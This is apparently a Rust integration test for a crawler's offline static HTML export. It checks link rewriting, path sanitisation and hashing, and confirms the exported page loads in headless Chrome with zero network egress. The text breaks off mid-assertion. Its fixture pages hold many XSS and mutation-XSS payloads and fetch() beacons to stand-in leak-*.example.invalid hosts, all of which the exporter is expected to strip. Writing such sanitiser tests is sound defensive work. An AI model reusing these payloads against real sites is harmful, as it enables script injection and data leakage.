//! Browsable static HTML folder Export integration tests (`run.export_static`
//! and `static_export.save_as`; ADRs 0003, 0095, 0103, 0116, 0122; spec #4758,
//! ticket #4867):
//! - Offline export from committed WARC (`warc.enabled = true, content = "all"`)
//!   after dropping the loopback fixture completely;
//! - `<base>` resolution and stripping, redirect chain + `#fragment` rewriting,
//!   query-variant `--q-` files, reserved/unsafe path sanitization (`/CON/a:b`),
//!   403 unauthorized exclusion into `missing.json`, active-code / CSS / `srcdoc`
//!   stripping, distinct `source_sha256` vs `rewritten_sha256` on HTML/CSS and
//!   identical hashes on binary PNG, and `manifest.json` SHA-256 verification;
//! - Real headless Chrome for Testing opening `file://<out>/index.html` behind a
//!   counting loopback `--proxy-server` and `--log-net-log`: 0 proxy hits and 0
//!   non-loopback `NetLog` sockets;
//! - Atomic whole-folder switch: cross-linked prior output preserves external
//!   symlink/hardlink targets, bad target paths refuse pre-switch, deterministic
//!   cancel (`static_export.save_as` with 0 credits + `$/cancel`), Linux full
//!   tmpfs (`ENOSPC` exit 14 before switch), and `0o300` parent `EACCES`
//!   post-switch (`replaced: true, durability: "uncertain", side: "program",
//!   retryable: false`, no rollback);
//! - Surface parity across CLI (`--attached` & `--daemon`, exit 13 & 14), Rust
//!   SDK (async + blocking, Linked + Daemon, `CrawlRun` + `CrawlRunView`), MCP
//!   (`crawl` + `data` profiles), and Daemon HTTP JSON-RPC (`POST /v1/rpc`).
#![expect(
    clippy::disallowed_methods,
    reason = "integration tests spawn Foxhound/Chromium, inspect exported folders, and serve a loopback fixture"
)]
#![expect(
    clippy::disallowed_types,
    reason = "integration tests serve an in-process loopback HTTP fixture, counting proxy, and HTTP RPC client"
)]

use std::collections::BTreeMap;
use std::fmt::Write as _;
use std::io::{Read as _, Write as _};
use std::net::{IpAddr, Ipv4Addr, SocketAddr, TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{ChildStdin, Command, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

use goodfetch_foxhound::settings::{
    Settings, consent, crawl as crawl_settings, egress, fetch, network, politeness,
    site_preferences, warc,
};
use goodfetch_foxhound::{
    ConnectOptions, Crawl, CrawlContext, Dataset, EngineChoice, Foxhound, RunId, Seed,
};
use goodfetch_protocol::catalog::{PROTOCOL_VERSION, Product};
use goodfetch_protocol::connection::Surface;
use goodfetch_protocol::foxhound::static_export::{StaticMissingReason, StaticResourceKind};
use goodfetch_protocol::run::Lifecycle;
use goodfetch_test_client::{Attached, DaemonClient, Hello};
use goodfetch_test_support::{
    DAEMON_DEADLINE, Daemon, NetLog, RuntimeFile, SocketTransport, StrictStdout, TestEnv,
    browser_cache, chrome_for_testing_dumping_dom, cli, real_time_runtime,
};
use serde_json::{Value, json};
use sha2::{Digest as _, Sha256};

use crate::{FOXHOUND, attached, collect_files};

const PKG_VERSION: &str = env!("CARGO_PKG_VERSION");

/// Valid 1x1 transparent PNG image for asset hash and browser rendering checks.
const PIXEL_PNG: &[u8] = &[
    0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D, 0x49, 0x48, 0x44, 0x52,
    0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x06, 0x00, 0x00, 0x00, 0x1F, 0x15, 0xC4,
    0x89, 0x00, 0x00, 0x00, 0x0D, 0x49, 0x44, 0x41, 0x54, 0x78, 0x9C, 0x63, 0x00, 0x01, 0x00, 0x00,
    0x05, 0x00, 0x01, 0x0D, 0x0A, 0x2D, 0xB4, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4E, 0x44, 0xAE,
    0x42, 0x60, 0x82,
];

#[derive(Clone)]
struct Route {
    status: u16,
    reason: &'static str,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
}

impl Route {
    fn html(body: impl Into<Vec<u8>>) -> Self {
        Self {
            status: 200,
            reason: "OK",
            headers: vec![(
                "Content-Type".to_owned(),
                "text/html; charset=utf-8".to_owned(),
            )],
            body: body.into(),
        }
    }

    fn css(body: impl Into<Vec<u8>>) -> Self {
        Self {
            status: 200,
            reason: "OK",
            headers: vec![(
                "Content-Type".to_owned(),
                "text/css; charset=utf-8".to_owned(),
            )],
            body: body.into(),
        }
    }

    fn png(body: &[u8]) -> Self {
        Self {
            status: 200,
            reason: "OK",
            headers: vec![("Content-Type".to_owned(), "image/png".to_owned())],
            body: body.to_vec(),
        }
    }

    fn svg(body: impl Into<Vec<u8>>) -> Self {
        Self {
            status: 200,
            reason: "OK",
            headers: vec![(
                "Content-Type".to_owned(),
                "image/svg+xml; charset=utf-8".to_owned(),
            )],
            body: body.into(),
        }
    }

    fn redirect_301(location: &str) -> Self {
        Self {
            status: 301,
            reason: "Moved Permanently",
            headers: vec![("Location".to_owned(), location.to_owned())],
            body: Vec::new(),
        }
    }

    fn forbidden(body: &str) -> Self {
        Self {
            status: 403,
            reason: "Forbidden",
            headers: vec![(
                "Content-Type".to_owned(),
                "text/html; charset=utf-8".to_owned(),
            )],
            body: body.as_bytes().to_vec(),
        }
    }
}

/// In-process loopback HTTP/1.1 fixture serving `static.test:<port>`.
struct StaticFixture {
    addr: SocketAddr,
    stop: Arc<AtomicBool>,
    handle: Option<thread::JoinHandle<()>>,
}

impl StaticFixture {
    fn start(build_routes: impl FnOnce(u16) -> BTreeMap<String, Route>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let routes = build_routes(addr.port());
        let stop = Arc::new(AtomicBool::new(false));
        let flag = Arc::clone(&stop);
        let handle = thread::spawn(move || {
            while let Ok((mut stream, _)) = listener.accept() {
                if flag.load(Ordering::Acquire) {
                    break;
                }
                let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                let mut buf = [0_u8; 8192];
                let n = stream.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let target = req
                    .lines()
                    .next()
                    .and_then(|line| line.split_whitespace().nth(1))
                    .unwrap_or("/");
                let route = routes.get(target).cloned().unwrap_or_else(|| Route {
                    status: 404,
                    reason: "Not Found",
                    headers: vec![("Content-Type".to_owned(), "text/plain".to_owned())],
                    body: b"not found".to_vec(),
                });
                let mut response = format!(
                    "HTTP/1.1 {} {}\r\nContent-Length: {}\r\nConnection: close\r\n",
                    route.status,
                    route.reason,
                    route.body.len()
                );
                for (name, value) in &route.headers {
                    let _ = write!(response, "{name}: {value}\r\n");
                }
                response.push_str("\r\n");
                let _ = stream.write_all(response.as_bytes());
                let _ = stream.write_all(&route.body);
                let _ = stream.flush();
            }
        });
        Self {
            addr,
            stop,
            handle: Some(handle),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://static.test:{}{path}", self.addr.port())
    }
}

impl Drop for StaticFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Release);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

/// Counting loopback TCP listener used as Chromium's `--proxy-server` to prove
/// zero page-triggered proxy requests while opening an exported `file://` page.
struct CountingProxy {
    addr: SocketAddr,
    stop: Arc<AtomicBool>,
    requests: Arc<Mutex<Vec<String>>>,
    handle: Option<thread::JoinHandle<()>>,
}

impl CountingProxy {
    fn start() -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let stop = Arc::new(AtomicBool::new(false));
        let requests: Arc<Mutex<Vec<String>>> = Arc::default();
        let stop_flag = Arc::clone(&stop);
        let log = Arc::clone(&requests);
        let handle = thread::spawn(move || {
            while let Ok((mut stream, _)) = listener.accept() {
                if stop_flag.load(Ordering::Acquire) {
                    break;
                }
                let _ = stream.set_read_timeout(Some(Duration::from_secs(2)));
                let mut buf = [0_u8; 2048];
                let n = stream.read(&mut buf).unwrap_or(0);
                if n == 0 {
                    continue;
                }
                let first_line = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_owned();
                log.lock().unwrap().push(first_line);
                let _ = stream.write_all(
                    b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                );
            }
        });
        Self {
            addr,
            stop,
            requests,
            handle: Some(handle),
        }
    }

    fn requests(&self) -> Vec<String> {
        self.requests.lock().unwrap().clone()
    }

    fn proxy_url(&self) -> String {
        format!("http://{}", self.addr)
    }
}

impl Drop for CountingProxy {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Release);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

/// Stops the Daemon rooted at `home` when dropped so no Daemon outlives a test.
struct StopsHome(PathBuf);

impl Drop for StopsHome {
    fn drop(&mut self) {
        let _ = Command::new(FOXHOUND)
            .env("GOODFETCH_HOME", &self.0)
            .args(["daemon", "stop"])
            .output();
    }
}

/// Restores `0o700` permissions on `dir` on drop so `TestEnv` teardown never
/// fails after a `0o300` write-only parent test.
#[cfg(unix)]
struct RestoreMode(PathBuf);

#[cfg(unix)]
impl Drop for RestoreMode {
    fn drop(&mut self) {
        use std::os::unix::fs::PermissionsExt as _;
        let _ = std::fs::set_permissions(&self.0, std::fs::Permissions::from_mode(0o700));
    }
}

fn sha256_hex(bytes: &[u8]) -> String {
    data_encoding::HEXLOWER.encode(&Sha256::digest(bytes))
}

fn sorted_dir_names(dir: &Path) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir)
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

fn warc_crawl_settings() -> Value {
    json!({
        "fetch": {
            "tier": "http",
            "refresh": { "max_delay": 0 },
        },
        "network": { "resolve": { "static.test": ["127.0.0.1"] } },
        "egress": { "private_ranges": ["127.0.0.1/32", "static.test"] },
        "politeness": { "domain": { "delay": 0 } },
        "site_preferences": { "respect_robots_txt": false },
        "consent": { "handling": "off" },
        "crawl": {
            "retry": { "max": 0 },
            "handle_statuses": [403],
            "content_types": ["text/html", "text/css", "image/png", "image/svg+xml"],
        },
        "warc": {
            "enabled": true,
            "content": "all",
            "compression": "none",
        },
    })
}

fn crawl_warc_run(engine: &mut Attached, run_id: &str, urls: &[String]) {
    let seeds: Vec<Value> = urls
        .iter()
        .map(|url| json!({ "url": url, "label": "page" }))
        .collect();
    let started = engine.call(
        "start",
        "crawl.start",
        &json!({
            "run_id": run_id,
            "seeds": seeds,
            "labels": { "page": {} },
            "datasets": [],
            "extraction": {
                "formats": { "markdown": true },
                "follow": "none",
            },
            "settings": warc_crawl_settings(),
        }),
        &mut |_| None,
    );
    assert!(started.get("result").is_some(), "crawl.start: {started}");
    let finished = engine.call(
        "finish",
        "run.finish",
        &json!({ "run_id": run_id }),
        &mut |_| None,
    );
    assert_eq!(
        finished["result"]["lifecycle"],
        json!("finished"),
        "run.finish: {finished}"
    );
}

fn build_simple_fixture() -> StaticFixture {
    StaticFixture::start(|_port| {
        BTreeMap::from([
            (
                "/".to_owned(),
                Route::html(
                    "<!doctype html><html><head><title>Simple</title></head>\
                     <body><h1>Simple Static Site</h1>\
                     <script>window.__stripped = true;</script>\
                     <a href=\"/page-two\">Two</a>\
                     <img src=\"/assets/pixel.png\" alt=\"p\"></body></html>",
                ),
            ),
            (
                "/page-two".to_owned(),
                Route::html(
                    "<!doctype html><html><body><h2>Page Two</h2><a href=\"/\">Back</a></body></html>",
                ),
            ),
            ("/assets/pixel.png".to_owned(), Route::png(PIXEL_PNG)),
        ])
    })
}

fn verify_folder_manifest(out_dir: &Path, expected_manifest_sha256: &str) -> Value {
    let manifest_bytes = std::fs::read(out_dir.join("manifest.json"))
        .unwrap_or_else(|e| panic!("reading manifest.json in {}: {e}", out_dir.display()));
    assert_eq!(
        sha256_hex(&manifest_bytes),
        expected_manifest_sha256,
        "manifest.json SHA-256 mismatch in {}",
        out_dir.display()
    );
    let manifest: Value = serde_json::from_slice(&manifest_bytes).unwrap();
    assert_eq!(manifest["entry_point"], json!("index.html"));
    assert!(out_dir.join("index.html").is_file());
    assert!(out_dir.join("missing.json").is_file());
    manifest
}

fn send_mcp_jsonrpc(stdin: &mut ChildStdin, value: &Value) {
    let mut bytes = serde_json::to_vec(value).unwrap();
    bytes.push(b'\n');
    stdin.write_all(&bytes).unwrap();
    stdin.flush().unwrap();
}

fn run_mcp_export_static(env: &TestEnv, profile: Option<&str>, run_id: &str, out_dir: &Path) {
    let mut cmd = Command::new(FOXHOUND);
    cmd.env_clear()
        .envs(env.env_os())
        .args(["mcp", "--attached"]);
    if let Some(name) = profile {
        cmd.args(["--profile", name]);
    }
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let process = env.spawn(&mut cmd).unwrap();
    let mut stdout = StrictStdout::of(&process)
        .unwrap()
        .within(Duration::from_secs(30));
    let mut stdin = process.child().stdin.take().unwrap();

    send_mcp_jsonrpc(
        &mut stdin,
        &json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-11-25",
                "capabilities": {},
                "clientInfo": { "name": "static-export-mcp-it", "version": "1.0.0" }
            }
        }),
    );
    let init = stdout.try_next().unwrap().expect("MCP initialize reply");
    assert_eq!(init["result"]["serverInfo"]["name"], "goodfetch-foxhound");
    send_mcp_jsonrpc(
        &mut stdin,
        &json!({ "jsonrpc": "2.0", "method": "notifications/initialized" }),
    );

    send_mcp_jsonrpc(
        &mut stdin,
        &json!({ "jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {} }),
    );
    let listed = stdout.try_next().unwrap().expect("MCP tools/list reply");
    let tool_names: Vec<&str> = listed["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(
        tool_names.contains(&"run_export_static"),
        "MCP profile {profile:?} must expose run_export_static: {tool_names:?}"
    );
    assert!(
        !tool_names.contains(&"static_export_save_as"),
        "MCP profile {profile:?} must NOT expose SDK-only static_export_save_as"
    );

    send_mcp_jsonrpc(
        &mut stdin,
        &json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "name": "run_export_static",
                "arguments": {
                    "run_id": run_id,
                    "path": out_dir.display().to_string(),
                }
            }
        }),
    );
    let reply = stdout
        .try_next()
        .unwrap()
        .expect("MCP run_export_static reply");
    assert_ne!(
        reply["result"]["isError"],
        Value::Bool(true),
        "MCP run_export_static failed: {reply}"
    );
    let structured = &reply["result"]["structuredContent"];
    assert_eq!(structured["entry_point"], json!("index.html"));
    assert_eq!(structured["written"], json!(true));
    let manifest_sha = structured["manifest_sha256"].as_str().unwrap();
    verify_folder_manifest(out_dir, manifest_sha);

    drop(stdin);
    drop(stdout);
    let _ = process.child().wait();
}

fn post_http_rpc(address: SocketAddr, token: &str, body: &Value) -> (u16, Value) {
    let payload = body.to_string();
    let protocol = PROTOCOL_VERSION.to_string();
    let mut stream = TcpStream::connect(address).unwrap();
    stream
        .set_read_timeout(Some(Duration::from_secs(30)))
        .unwrap();
    let request = format!(
        "POST /v1/rpc HTTP/1.1\r\n\
         Host: {address}\r\n\
         Authorization: Bearer {token}\r\n\
         Goodfetch-Protocol: {protocol}\r\n\
         Goodfetch-Product: {}\r\n\
         Goodfetch-Form: catalog\r\n\
         Content-Type: application/json\r\n\
         Content-Length: {}\r\n\
         Connection: close\r\n\r\n\
         {payload}",
        Product::Foxhound.as_str(),
        payload.len()
    );
    stream.write_all(request.as_bytes()).unwrap();
    let mut raw = Vec::new();
    stream.read_to_end(&mut raw).unwrap();
    let text = String::from_utf8(raw).unwrap();
    let (head, response_body) = text.split_once("\r\n\r\n").unwrap();
    let status: u16 = head
        .lines()
        .next()
        .unwrap()
        .split_whitespace()
        .nth(1)
        .unwrap()
        .parse()
        .unwrap();
    let parsed: Value = serde_json::from_str(response_body).unwrap();
    (status, parsed)
}

fn cli_json(env: &TestEnv, arguments: &[&str]) -> Value {
    let output = cli(env, FOXHOUND).args(arguments).run().unwrap();
    assert_eq!(
        output.exit,
        Some(0),
        "cli {arguments:?} failed:\nstdout: {}\nstderr: {}",
        output.stdout,
        output.stderr
    );
    serde_json::from_str(&output.stdout).unwrap()
}

fn daemon_http_listener_address(env: &TestEnv) -> SocketAddr {
    let found = RuntimeFile::read(&RuntimeFile::path(env.home(), PKG_VERSION)).unwrap();
    let mut client = DaemonClient::opened(
        &found.endpoint,
        &Hello::needing(Product::Foxhound)
            .surface(Surface::Rust)
            .token(&found.token),
    );
    let status = client.call(1, "daemon.status", &json!({}));
    status["result"]["http_listener"]
        .as_str()
        .expect("http_listener address in daemon.status")
        .parse()
        .unwrap()
}

fn assert_missing_contains(
    missing: &[Value],
    url_fragment: &str,
    expected_kind: Option<StaticResourceKind>,
    expected_reason: StaticMissingReason,
) {
    let expected_reason_str = serde_json::to_value(expected_reason).unwrap();
    let expected_kind_str = expected_kind.map(|k| serde_json::to_value(k).unwrap());
    let matched = missing.iter().any(|entry| {
        let url_ok = entry["url"]
            .as_str()
            .is_some_and(|u| u.contains(url_fragment));
        let reason_ok = entry["reason"] == expected_reason_str;
        let kind_ok = expected_kind_str
            .as_ref()
            .is_none_or(|k| &entry["kind"] == k);
        url_ok && reason_ok && kind_ok
    });
    assert!(
        matched,
        "missing.json lacked url containing `{url_fragment}` (kind={expected_kind:?}, reason={expected_reason:?}): {missing:#?}"
    );
}

#[cfg(unix)]
fn assert_post_switch_eacces_error(details: &Value) {
    assert_eq!(details["code"], json!("file_write_failed"), "{details}");
    assert_eq!(details["retryable"], json!(false), "{details}");
    assert_eq!(details["replaced"], json!(true), "{details}");
    assert_eq!(details["durability"], json!("uncertain"), "{details}");
    assert_eq!(details["side"], json!("program"), "{details}");
    assert_eq!(details["reason"], json!("permission_denied"), "{details}");
    assert_eq!(details["os_code"], json!("EACCES"), "{details}");
}

/// Offline `run.export_static` after dropping the loopback HTTP fixture proves:
/// `<base>` resolution and removal, 301 redirect chain + `#fragment` rewriting,
/// deterministic `--q-` query variants, reserved/unsafe path sanitization
/// (`/CON/a:b?x=1`), 403 unauthorized exclusion into `missing.json`, active-code
/// / CSS / `srcdoc` stripping, distinct `source_sha256` vs `rewritten_sha256`
/// on HTML/CSS and equal hashes on binary PNG, `manifest.json` SHA-256, and
/// real headless Chrome for Testing opening `file://<out>/index.html` with 0
/// counting-proxy hits and 0 non-loopback `NetLog` sockets (#4867).
/// Covers: `operation:run.export_static`
#[test]
fn static_export_rewrites_sanitizes_hashes_and_renders_offline_with_zero_egress() {
    let env = TestEnv::new();
    let cache = browser_cache(&env).expect("Playwright Chrome for Testing installed");

    let fixture = StaticFixture::start(|port| {
        let base = format!("http://static.test:{port}");
        let index_html = format!(
            "<!doctype html>\
             <html>\
             <head>\
               <meta charset=\"utf-8\">\
               <title>Static Export Home</title>\
               <base href=\"{base}/assets/\">\
               <meta http-equiv=\"refresh\" content=\"1;url=https://leak-refresh.example.invalid/go\">\
               <meta http-equiv=\"ref&#x72;esh\" content=\"0;url=https://leak-entity-meta.example.invalid/go\">\
               <link rel=\"preconnect\" href=\"https://leak-preconnect.example.invalid\">\
               <link rel=\"alternate preload\" as=\"image\" imagesrcset=\"https://leak-imagesrcset.example.invalid/hero.png 1x\">\
               <link rel=\"stylesheet\" href=\"app.css\">\
               <style>\
                 @import url(\"https://leak-style.example.invalid/ext.css\");\
                 @\\69mport \"https://leak-style-escape.example.invalid/esc.css\";\
                 .ok {{ background-image: url(\"pixel.png\"); }}\
                 .bad {{ background-image: url(\"https://leak-style.example.invalid/bg.png\"); }}\
                 .imgset {{ background-image: image-set(\"https://leak-imageset.example.invalid/1x.png\" 1x, \"pixel.png\" 2x); }}\
               </style>\
             </head>\
             <body>\
               <h1>Static Export Home</h1>\
               <img id=\"local-px\" src=\"pixel.png\" alt=\"local\">\
               <img id=\"local-svg\" src=\"graphic.svg\" alt=\"svg\">\
               <img id=\"remote-px\" src=\"https://leak-img.example.invalid/tracker.png\" alt=\"remote\">\
               <input id=\"img-input\" type=\"image\" src=\"https://leak-input.example.invalid/btn.png\" alt=\"Go\">\
               <a id=\"about-link\" href=\"/old-about#team\" ping=\"https://leak-ping.example.invalid/p\">About</a>\
               <a id=\"search-1\" href=\"/search?v=1\">Search 1</a>\
               <a id=\"search-2\" href=\"/search?v=2\">Search 2</a>\
               <a id=\"unsafe-link\" href=\"/CON/a:b?x=1\">Unsafe</a>\
               <a id=\"secret-link\" href=\"/secret\">Secret</a>\
               <a id=\"missing-link\" href=\"/uncaptured.html\">Uncaptured</a>\
               <a id=\"js-link\" href=\"javascript:alert(1)\">JS</a>\
               <button onclick=\"fetch('https://leak-click.example.invalid/c')\">Btn</button>\
               <div style=\"background: url(https://leak-inline.example.invalid/i.png)\">Inline</div>\
               <div style=\"background:&#x75;rl(https://leak-entity-style.example.invalid/e.png)\">EntityStyle</div>\
               <script>document.body.setAttribute('data-xss','ran');fetch('https://leak-script.example.invalid/b');</script>\
               <script src=\"https://leak-src.example.invalid/app.js\"></script>\
               <noscript><img src=\"https://leak-noscript.example.invalid/ns.gif\"></noscript>\
               <object data=\"https://leak-obj.example.invalid/a.bin\"></object>\
               <style/>body {{ background: url(\"https://leak-sc-style.example.invalid/s.png\"); }}</style>\
               <script/>var s = \"<img src='https://leak-sc-script.example.invalid/a.png' onerror='document.body.setAttribute(\\\"data-\\\"+\\\"xss\\\",\\\"sc\\\");fetch(\\\"https://leak-sc-script.example.invalid/x\\\")'>\";</script>\
               <noscript/><img src=\"https://leak-sc-noscript.example.invalid/i.png\"></noscript>\
               <math><style>&lt;img src=\"https://leak-math-mxss.example.invalid/m.png\" onerror=\"document.body.setAttribute('data-'+'xss','mxss');fetch('https://leak-math-mxss.example.invalid/x')\"&gt;</style><mtext href=\"javascript:alert(1)\">MathLink</mtext></math>\
               <svg/><style/>body {{ background: url(\"https://leak-f1-svg.example.invalid/a.png\"); }}</style>\
               <math/><style/>body {{ background: url(\"https://leak-f1-math.example.invalid/b.png\"); }}</style>\
               <math><annotation-xml encoding=\"&#x74;ext/html\"><style/>body {{ background: url(\"https://leak-f2-ann.example.invalid/c.png\"); }}</style></annotation-xml></math>\
               <svg><svg><p><style/>body {{ background: url(\"https://leak-f2-breakout.example.invalid/d.png\"); }}</style></p>\
               <math><mtext><mglyph><title><p><script>document.body.setAttribute('data-xss','f3a');fetch('https://leak-f3a.example.invalid/x')</script></p></title></mglyph></mtext></math>\
               <math><mtext><mglyph><title><img src=\"https://leak-f3b.example.invalid/i.png\" onerror=\"document.body.setAttribute('data-xss','f3b');fetch('https://leak-f3b.example.invalid/x')\"></title></mglyph></mtext></math>\
               <select><xmp><script>document.body.setAttribute('data-xss','f4');fetch('https://leak-f4.example.invalid/x')</script></xmp></select>\
               <math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src='https://leak-foster.example.invalid/f.png' onerror=document.body.setAttribute('data-xss','foster')&gt;\"></style></mglyph></table></mtext></math>\
               <svg><a href=\"https://leak-r6-svg-badge.example.invalid/t\">x</a><rect id=\"r6-svg-rect\" width=\"4\" height=\"4\"></rect><animateColor attributeName=\"fill\" to=\"url(https://leak-r6-ac.example.invalid/a.svg#g)\" dur=\"1s\"/></svg>\
               <math><mi href=\"https://leak-r6-math-badge.example.invalid/t\">x</mi><style>body > p {{ color: green; }}</style></math>\
               <div><template shadowrootmode=\"open\"><script>document.body.setAttribute('data-xss','dsd');fetch('https://leak-dsd.example.invalid/x')</script><img src=\"https://leak-dsd.example.invalid/i.png\"><style>p {{ background: url(\"https://leak-dsd.example.invalid/c.png\"); }}</style><p>SafeDSD</p></template></div>\
               <form action=\"https://leak-form.example.invalid/submit\"></form>\
               <iframe srcdoc=\"<!doctype html><html><body><script>fetch('https://leak-srcdoc.example.invalid/inline')</script><script src='https://leak-srcdoc.example.invalid/s.js'></script><img src='https://leak-srcdoc.example.invalid/p.png'><a href='/about'>Inner</a></body></html>\"></iframe>\
               <iframe srcdoc=\"&lt;script&gt;fetch('https://leak-entity-srcdoc.example.invalid/x.js')&lt;/script&gt;&lt;img src=&quot;https://leak-entity-srcdoc.example.invalid/p.png&quot;&gt;&lt;p&gt;SafeInner&lt;/p&gt;\"></iframe>\
             </body>\
             </html>"
        );
        let about_html = "<!doctype html><html><head><link rel=\"stylesheet\" href=\"/assets/app.css\"></head>\
                          <body><h1 id=\"team\">About Team</h1><a href=\"/\">Home</a></body></html>";
        let quirks_html = "<html><body>\
                           <svg><a href=\"https://leak-r6-q-svg-a.example.invalid/t\">x</a><link rel=\"stylesheet\" href=\"data:image/png,@import url('https://leak-r6-q-svg-link.example.invalid/a.css');\"></svg>\
                           <math><mi href=\"https://leak-r6-q-math-mi.example.invalid/t\">x</mi><link rel=\"stylesheet\" href=\"data:image/png,@import url('https://leak-r6-q-math-link.example.invalid/b.css');\"></math>\
                           <svg><iframe src=\"https://leak-r6-q-svg-iframe.example.invalid/t\"></iframe><link rel=\"stylesheet\" href=\"data:image/png,@import url('https://leak-r6-q-iframe-link.example.invalid/c.css');\"></svg>\
                           <p>QuirksSafe</p></body></html>";
        let css = "@import url(\"https://leak-css.example.invalid/theme.css\");\n\
                   @\\69mport \"https://leak-css-escape.example.invalid/esc.css\";\n\
                   .hero { background-image: url(\"pixel.png\"); }\n\
                   .remote { background-image: url(\"https://leak-css.example.invalid/remote.png\"); }\n\
                   .esc { background-image: \\75rl(\"https://leak-css-escape.example.invalid/esc.png\"); }\n\
                   .imgset { background-image: image-set(\"https://leak-imageset.example.invalid/1x.png\" 1x, \"pixel.png\" 2x); }\n";
        let svg = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
                   <!DOCTYPE svg [ <!-- ' --> ]>\n\
                   <?xml-stylesheet type=\"text/css\" href=\"https://leak-svg-pi.example.invalid/pi.css\"?>\n\
                   <svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" viewBox=\"0 0 10 10\">\n\
                     <style><![CDATA[/* > </style> */ @\\69mport \"https://leak-svg-css.example.invalid/s.css\"; svg > rect { fill: url(\"https://leak-svg-f5.example.invalid/f5.png\"); }]]></style>\n\
                     <rect width=\"10\" height=\"10\" fill=\"url(https://leak-svg-pres.example.invalid/grad.svg#g)\" filter=\"url(https://leak-svg-pres.example.invalid/f.svg#f)\">\n\
                       <animate attributeName=\"x\" from=\"0\" to=\"5\" dur=\"1s\"/>\n\
                     </rect>\n\
                     <image xlink:href=\"https://leak-svg-xlink.example.invalid/img.png\" width=\"10\" height=\"10\"/>\n\
                     <a xlink:href=\"https://leak-svg-link.example.invalid/out\"><text x=\"1\" y=\"5\">SVG</text></a>\n\
                   </svg>\n";

        BTreeMap::from([
            ("/".to_owned(), Route::html(index_html)),
            ("/old-about".to_owned(), Route::redirect_301("/about")),
            ("/about".to_owned(), Route::html(about_html)),
            ("/quirks".to_owned(), Route::html(quirks_html)),
            (
                "/search?v=1".to_owned(),
                Route::html("<!doctype html><html><body><h1>Search V1</h1></body></html>"),
            ),
            (
                "/search?v=2".to_owned(),
                Route::html("<!doctype html><html><body><h1>Search V2</h1></body></html>"),
            ),
            (
                "/CON/a:b?x=1".to_owned(),
                Route::html("<!doctype html><html><body><h1>Unsafe Path OK</h1></body></html>"),
            ),
            (
                "/secret".to_owned(),
                Route::forbidden("<html><body>TOP-SECRET-FORBIDDEN-403</body></html>"),
            ),
            ("/assets/app.css".to_owned(), Route::css(css)),
            ("/assets/pixel.png".to_owned(), Route::png(PIXEL_PNG)),
            ("/assets/graphic.svg".to_owned(), Route::svg(svg)),
        ])
    });

    let old_about_url = fixture.url("/old-about");
    let about_url = fixture.url("/about");
    let quirks_url = fixture.url("/quirks");
    let search_v1_url = fixture.url("/search?v=1");
    let search_v2_url = fixture.url("/search?v=2");
    let unsafe_url = fixture.url("/CON/a:b?x=1");
    let css_url = fixture.url("/assets/app.css");
    let png_url = fixture.url("/assets/pixel.png");
    let svg_url = fixture.url("/assets/graphic.svg");

    let seeds = vec![
        fixture.url("/"),
        old_about_url.clone(),
        quirks_url.clone(),
        search_v1_url.clone(),
        search_v2_url.clone(),
        unsafe_url.clone(),
        fixture.url("/secret"),
        css_url.clone(),
        png_url.clone(),
        svg_url.clone(),
    ];

    let mut engine = attached(&env);
    crawl_warc_run(&mut engine, "static-rich", &seeds);

    // Drop the live loopback HTTP fixture completely BEFORE static export.
    drop(fixture);

    let out_dir = env.folder().join("exported-site");
    let reply = engine.call(
        "export-static",
        "run.export_static",
        &json!({
            "run_id": "static-rich",
            "path": out_dir.display().to_string(),
        }),
        &mut |_| None,
    );
    assert!(reply.get("result").is_some(), "run.export_static: {reply}");
    assert!(engine.finished());

    let result = &reply["result"];
    assert_eq!(result["written"], json!(true));
    assert_eq!(result["entry_point"], json!("index.html"));
    assert!(result["captured_files"].as_u64().unwrap_or(0) >= 1);

    let manifest_sha = result["manifest_sha256"].as_str().unwrap();
    let manifest = verify_folder_manifest(&out_dir, manifest_sha);
    assert_eq!(manifest["files"], result["files"]);
    assert_eq!(manifest["missing"], result["missing"]);

    let missing_disk: Value =
        serde_json::from_slice(&std::fs::read(out_dir.join("missing.json")).unwrap()).unwrap();
    assert_eq!(missing_disk, result["missing"]);
    let missing_list = missing_disk.as_array().unwrap();

    // Verify unauthorized 403, not_captured, active_code_removed, and stripped externals.
    assert_missing_contains(
        missing_list,
        "/secret",
        Some(StaticResourceKind::Document),
        StaticMissingReason::Unauthorized,
    );
    assert_missing_contains(
        missing_list,
        "/uncaptured.html",
        Some(StaticResourceKind::Document),
